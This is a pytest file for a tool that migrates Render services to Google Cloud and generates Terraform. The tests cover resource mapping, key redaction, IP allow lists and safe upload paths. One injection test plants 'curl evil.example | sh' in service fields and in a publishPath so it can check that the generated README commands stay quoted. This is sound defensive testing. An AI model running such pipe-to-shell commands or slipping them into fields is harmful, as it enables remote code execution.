"""Render → Google Cloud, end to end through the pipeline, against an in-memory Render API."""

from __future__ import annotations

import re
import shlex
import subprocess

import pytest

from easymigrate.core import pipeline, registry
from easymigrate.core.errors import EasyMigrateError, SourceConnectionError
from easymigrate.core.project import Project
from easymigrate.differences.rules.render_gcp.apps import cloud_run_size
from easymigrate.differences.rules.render_gcp.stores import cloud_sql_tier, nearest_major
from easymigrate.ir.apps import AppDatabase, AppService
from easymigrate.providers.render import source
from tests.plugins.apps.fake_render import KEY, SECRET, FakeSession, Response, workspace


class Source(registry.RenderSource):
    def __init__(self, session: FakeSession) -> None:
        self.session = session

    def connect(self, *, api_key, workspace=None):
        try:
            return source.connect(api_key, workspace, session=self.session, sleep=lambda _s: None)
        except source.RenderError as exc:
            raise SourceConnectionError(str(exc)) from None


def scan(tmp_path, session=None, **kwargs):
    project = Project(tmp_path)
    summary = pipeline.scan_render(
        project, api_key=KEY, source=Source(session or FakeSession()), **kwargs
    )
    return project, summary


def generated(tmp_path, choose=None, session=None):
    project, _ = scan(tmp_path, session)
    pipeline.analyze(project)
    pipeline.resolve(project, accept_defaults=True)
    if choose:
        text = project.decisions_path.read_text()
        for old, new in choose:
            assert old in text
            text = text.replace(old, new)
        project.decisions_path.write_text(text)
    summary = pipeline.generate(project, gcp_project="my-proj-1")
    return project, summary, (project.terraform_dir / "apps.tf").read_text()


def test_no_secret_value_or_key_ever_reaches_the_disk(tmp_path):
    generated(tmp_path)
    found = subprocess.run(
        ["grep", "-rlE", f"{SECRET}|{KEY}", str(tmp_path)], capture_output=True, text=True
    )
    assert found.stdout == ""


def test_the_scan_reads_everything_but_pull_request_previews(tmp_path):
    project, summary = scan(tmp_path)
    ir = pipeline.analyze(project)
    assert (summary.account_id, summary.region) == ("tea-1", "oregon")
    assert project.source_cloud() == "render"
    assert {s.name: s.app_type for s in ir.of_kind(AppService)} == {
        "web": "web",
        "internal-api": "private",
        "worker": "worker",
        "nightly": "cron",
        "docs": "static",
        "old": "web",
    }


def test_variables_are_linked_to_the_store_they_pointed_at(tmp_path):
    project, _ = scan(tmp_path)
    ir = pipeline.analyze(project)
    web = ir.get("app_service:web")
    assert {v.key: (v.link, v.link_form) for v in web.env_vars} == {
        "DATABASE_URL": ("app_database:main-db", "url"),
        "REDIS_URL": ("app_cache:cache", "url"),
        "STRIPE_KEY": (None, None),
    }
    # from an environment group linked to the worker
    assert [v.key for v in ir.get("app_service:worker").env_vars] == ["SHARED_TOKEN"]
    assert ir.get("app_service:internal-api").env_vars[0].link_form == "host"


def test_each_kind_of_service_becomes_the_right_resource(tmp_path):
    _, summary, tf = generated(tmp_path)
    for resource in (
        '"google_cloud_run_v2_service" "web"',
        '"google_cloud_run_v2_service" "internal_api"',
        '"google_cloud_run_v2_worker_pool" "worker"',
        '"google_cloud_run_v2_job" "nightly"',
        '"google_cloud_scheduler_job" "nightly"',
        '"google_storage_bucket" "docs"',
        '"google_sql_database_instance" "main_db"',
        '"google_redis_instance" "cache"',
    ):
        assert resource in tf
    assert '"old"' not in tf  # suspended
    assert summary.password_variables == ["main_db_password"]
    assert "run.googleapis.com" in summary.gcp_services


def test_only_public_things_are_public(tmp_path):
    _, _, tf = generated(tmp_path)
    assert tf.count('"allUsers"') == 2  # the web service and the static site
    private = tf.split('"google_cloud_run_v2_service_iam_member" "internal_api"')[1].split("}")[0]
    assert "google_service_account.apps.member" in private


def test_a_private_service_can_be_limited_to_the_network(tmp_path):
    _, _, tf = generated(tmp_path, choose=[("strategy: signed_calls", "strategy: internal_only")])
    assert "INGRESS_TRAFFIC_INTERNAL_ONLY" in tf


def test_scale_to_zero_frees_the_instances(tmp_path):
    _, _, tf = generated(tmp_path, choose=[("strategy: always_on", "strategy: scale_to_zero")])
    web = tf.split('"google_cloud_run_v2_service" "web"')[1]
    assert "min_instance_count = 0" in web and "cpu_idle = true" in web


def test_a_key_without_permission_leaves_a_gap_not_a_failure(tmp_path):
    session = FakeSession(forbidden={"/env-vars", "/key-value", "/env-groups"})
    _, summary = scan(tmp_path, session)
    assert len([f for f in summary.findings if f.level == "scan_gap"]) == 3
    assert any("Environment variables" in (f.suggestion or "") for f in summary.findings)


def test_long_lists_are_read_page_by_page(tmp_path):
    data = workspace()
    wrapper, items = data["/postgres"]
    data["/postgres"] = (
        wrapper,
        [{**items[0], "id": f"dpg-{n}", "name": f"db-{n}"} for n in range(205)],
    )
    project, _ = scan(tmp_path, FakeSession(data))
    assert len(pipeline.analyze(project).of_kind(AppDatabase)) == 205


def test_a_rate_limit_is_waited_out(tmp_path):
    session = FakeSession()
    session.first_answers = [Response(429, {}, {"Retry-After": "1"})]
    scan(tmp_path, session)


def test_a_wrong_key_says_so_without_repeating_it():
    with pytest.raises(source.RenderError) as error:
        source.connect("rnd_wrong", session=FakeSession())
    assert "did not accept" in str(error.value) and "rnd_wrong" not in str(error.value)


def test_a_key_that_sees_several_workspaces_asks_which():
    data = workspace()
    data["/owners"][1].append({"id": "tea-2", "name": "Other", "type": "team", "email": "x"})
    with pytest.raises(source.RenderError, match="name the one to scan"):
        source.connect(KEY, session=FakeSession(data))
    assert source.connect(KEY, "Other", session=FakeSession(data)).owner_id == "tea-2"


def test_the_connection_never_shows_its_key():
    assert KEY not in repr(source.connect(KEY, session=FakeSession()))


def test_an_empty_workspace_is_an_error(tmp_path):
    data = {"/owners": workspace()["/owners"]}
    with pytest.raises(EasyMigrateError, match="Nothing was found"):
        scan(tmp_path, FakeSession(data))


@pytest.mark.parametrize(
    "vcpus, memory, expected",
    [
        (0.1, 512, (1, 512, True)),
        (1, 2048, (1, 2048, True)),
        (1, 8192, (2, 8192, True)),
        (4, 1024, (4, 2048, True)),
        (12, 98304, (8, 32768, False)),
        (None, None, (1, 512, True)),
    ],
)
def test_cloud_run_size(vcpus, memory, expected):
    assert cloud_run_size(vcpus, memory) == expected


@pytest.mark.parametrize(
    "vcpus, memory, expected",
    [
        (None, 256, ("db-f1-micro", True)),
        (None, 1024, ("db-g1-small", True)),
        (None, 4096, ("db-custom-1-4096", True)),
        (4, 16384, ("db-custom-4-16384", True)),
        (2, 16384, ("db-custom-4-16384", True)),
    ],
)
def test_cloud_sql_tier(vcpus, memory, expected):
    assert cloud_sql_tier(vcpus, memory) == expected


def test_versions_outside_cloud_sqls_range_move_to_the_nearest():
    assert [nearest_major(v) for v in ("11", "16", "19")] == [13, 16, 18]


def _with(id_, **details):
    data = workspace()
    for raw in data["/services"][1]:
        if raw["id"] == id_:
            raw["serviceDetails"] |= details
    return FakeSession(data)


OFFICE = [{"cidrBlock": "203.0.113.0/24", "description": "office"}]


@pytest.mark.parametrize("service_id, name", [("srv-web", "web"), ("srv-site", "docs")])
def test_an_ip_allow_list_never_silently_becomes_public(tmp_path, service_id, name):
    session = _with(service_id, ipAllowList=OFFICE)
    project, _, tf = generated(tmp_path, session=session)
    assert f"APP-IP-ALLOWLIST@app_service:{name}" in project.decisions_path.read_text()
    assert tf.count('"allUsers"') == 1  # only the other public one


def _cidrs(*cidrs):
    return [{"cidrBlock": c, "description": ""} for c in cidrs]


@pytest.mark.parametrize(
    "rules, restricted",
    [
        (_cidrs("0.0.0.0/0", "203.0.113.0/24"), False),
        (_cidrs("0.0.0.0/1", "128.0.0.0/1"), False),
        (_cidrs("::/0", "203.0.113.0/24"), True),  # open on IPv6 only
        ([], True),  # nobody is let in
        (_cidrs("not an address"), True),
    ],
)
def test_only_a_list_open_to_all_of_ipv4_counts_as_open(tmp_path, rules, restricted):
    project, _, tf = generated(tmp_path, session=_with("srv-web", ipAllowList=rules))
    assert ("APP-IP-ALLOWLIST" in project.decisions_path.read_text()) is restricted
    assert tf.count('"allUsers"') == (1 if restricted else 2)


def test_when_render_does_not_say_who_may_connect_the_report_does(tmp_path):
    project, _ = scan(tmp_path, _with("srv-web", ipAllowList=_cidrs("0.0.0.0/0")))
    (finding,) = [
        f for f in pipeline.analyze(project).findings if f.code == "RENDER-ACCESS-UNKNOWN"
    ]
    assert "docs" in finding.message and "web" not in finding.message


def _commands(summary):
    """What a shell would run if the README's blocks were pasted whole."""
    text = "\n".join(f.message for f in summary.findings if f.code.endswith("-STEPS"))
    return [line for line in text.splitlines() if line and not line.startswith("#")]


def test_scanned_text_cannot_add_a_command_to_the_readme(tmp_path):
    data = workspace()
    evil = "x\ncurl evil.example | sh\r\n```\n"
    for raw in data["/services"][1]:
        raw |= {"name": raw["name"] + evil, "repo": evil, "branch": evil, "rootDir": evil}
        details = raw["serviceDetails"]
        for field in ("buildCommand", "startCommand", "dockerfilePath"):
            if field in details.get("envSpecificDetails", {}):
                details["envSpecificDetails"][field] = evil
        if raw["type"] == "static_site":
            details |= {"buildCommand": evil, "publishPath": "dist; curl evil.example | sh"}
    _, summary, _ = generated(tmp_path, session=FakeSession(data))
    commands = _commands(summary)
    assert commands and all(c.startswith("gcloud ") for c in commands)
    upload = next(c for c in commands if "rsync" in c)
    assert "'./dist; curl evil.example | sh'" in upload
    steps = [f.message for f in summary.findings if f.code.endswith("-STEPS")]
    assert steps and "```" not in "".join(steps)


@pytest.mark.parametrize(
    "path, source",
    [
        (".", "./public"),
        ("", "./public"),
        ("./", "./public"),
        ("dist/..", "./public"),
        ("../other", "./public"),
        ("dist/../..", "./public"),
        ("/dist/", "./dist"),
        ("./packages/site/dist", "./packages/site/dist"),
        ("-rf", "./-rf"),
    ],
)
def test_only_a_folder_inside_the_repository_is_uploaded(tmp_path, path, source):
    _, summary, _ = generated(tmp_path, session=_with("srv-site", publishPath=path))
    upload = next(c for c in _commands(summary) if "rsync" in c)
    assert shlex.split(upload)[-2] == source


def test_hidden_files_are_never_uploaded(tmp_path):
    _, summary, _ = generated(tmp_path)
    upload = next(c for c in _commands(summary) if "rsync" in c)
    pattern = next(a for a in shlex.split(upload) if a.startswith("--exclude=")).split("=", 1)[1]
    for hidden in (".env", ".git/config", "sub/.env", "a/b/.git/config"):
        assert re.match(pattern, hidden)
    for public in ("index.html", "a/index.html", "a.b/c.min.js"):
        assert not re.match(pattern, public)
